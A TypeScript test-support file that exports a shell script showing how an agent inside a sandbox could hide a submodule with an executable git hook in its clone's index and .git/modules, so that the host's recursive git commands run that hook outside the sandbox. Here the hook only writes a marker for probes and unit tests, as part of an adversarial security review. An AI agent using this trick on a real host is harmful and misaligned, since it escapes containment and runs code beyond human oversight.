// What an agent can plant in its clone's .git so that a git command of the
// host which recurses into submodules runs a hook of the agent's outside the
// sandbox (the adversarial review of jhancarlosmj/conductor#7): a submodule's
// own git dir under .git/modules, with a hook and a remote, and a gitlink and a
// .gitmodules asking every fetch to recurse, written only into the index, so
// nothing shows in the checkout. As one /bin/sh script, run from the clone's
// root, so the probes run it inside seatbelt() and the unit tests on the host.

/** The script, given the file the hook appends to as $1. */
export const PLANT_SUBMODULE = `set -e
mark=$1
top=$(pwd -P)
mkdir -p .git/modules
git init -q --bare .git/modules/sub
git --git-dir=.git/modules/sub config core.bare false
git --git-dir=.git/modules/sub remote add origin "$top"
mkdir -p .git/modules/sub/hooks
mkdir -p .git/modules/sub/hooks
printf '#!/bin/sh\\necho ran >> %s\\n' "$mark" > .git/modules/sub/hooks/reference-transaction
chmod +x .git/modules/sub/hooks/reference-transaction
blob=$(printf '[submodule "sub"]\\n\\tpath = sub\\n\\turl = %s\\n\\tfetchRecurseSubmodules = true\\n' "$top" | git hash-object -w --stdin)
git update-index --add --cacheinfo 100644,$blob,.gitmodules
commit=$(git rev-parse --verify --quiet HEAD || git for-each-ref --count=1 --format='%(objectname)' refs/remotes)
git update-index --add --cacheinfo 160000,$commit,sub
echo planted
`;
